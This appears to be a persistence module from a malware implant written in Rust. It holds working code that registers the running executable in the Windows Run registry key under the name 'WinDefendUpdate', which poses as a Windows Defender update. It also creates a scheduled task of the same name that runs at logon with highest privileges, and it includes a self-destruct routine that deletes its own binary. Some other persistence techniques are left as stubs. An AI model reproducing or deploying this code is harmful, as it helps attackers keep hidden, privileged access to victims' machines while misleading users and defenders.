// src/modules/persistence.rs
use serde_json::{json, Value};

#[cfg(windows)]
pub fn reg() -> Value {
    let exe = std::env::current_exe().unwrap_or_default();
    let exe_str = exe.to_string_lossy().to_string();
    let out = std::process::Command::new("reg")
        .args(["add", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "/v", "WinDefendUpdate", "/t", "REG_SZ", "/d", &exe_str, "/f"])
        .output();
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

#[cfg(not(windows))]
pub fn reg() -> Value { json!({"error": "not windows"}) }

pub fn task() -> Value {
    let exe = std::env::current_exe().unwrap_or_default().to_string_lossy().to_string();
    let out = std::process::Command::new("schtasks")
        .args(["/create", "/tn", "WinDefendUpdate", "/tr", &exe, "/sc", "onlogon", "/rl", "highest", "/f"])
        .output();
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn service() -> Value { json!({"error": "not implemented"}) }
pub fn startup() -> Value { json!({"error": "not implemented"}) }
pub fn wmi() -> Value { json!({"error": "not implemented"}) }
pub fn schtask() -> Value { task() }
pub fn com() -> Value { json!({"error": "not implemented"}) }
pub fn dll() -> Value { json!({"error": "not implemented"}) }

pub fn all() -> Value {
    json!({"reg": reg(), "task": task()})
}

pub fn remove() -> Value {
    let _ = std::process::Command::new("reg").args(["delete", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "/v", "WinDefendUpdate", "/f"]).output();
    let _ = std::process::Command::new("schtasks").args(["/delete", "/tn", "WinDefendUpdate", "/f"]).output();
    json!({"ok": true})
}

pub fn install_quiet() {
    let _ = reg();
}

pub fn selfdestruct() -> Value {
    let exe = std::env::current_exe().unwrap_or_default().to_string_lossy().to_string();
    let _ = std::process::Command::new("cmd")
        .args(["/C", &format!("ping 127.0.0.1 -n 3 > nul & del /f /q \"{}\"", exe)])
        .spawn();
    std::process::exit(0);
}
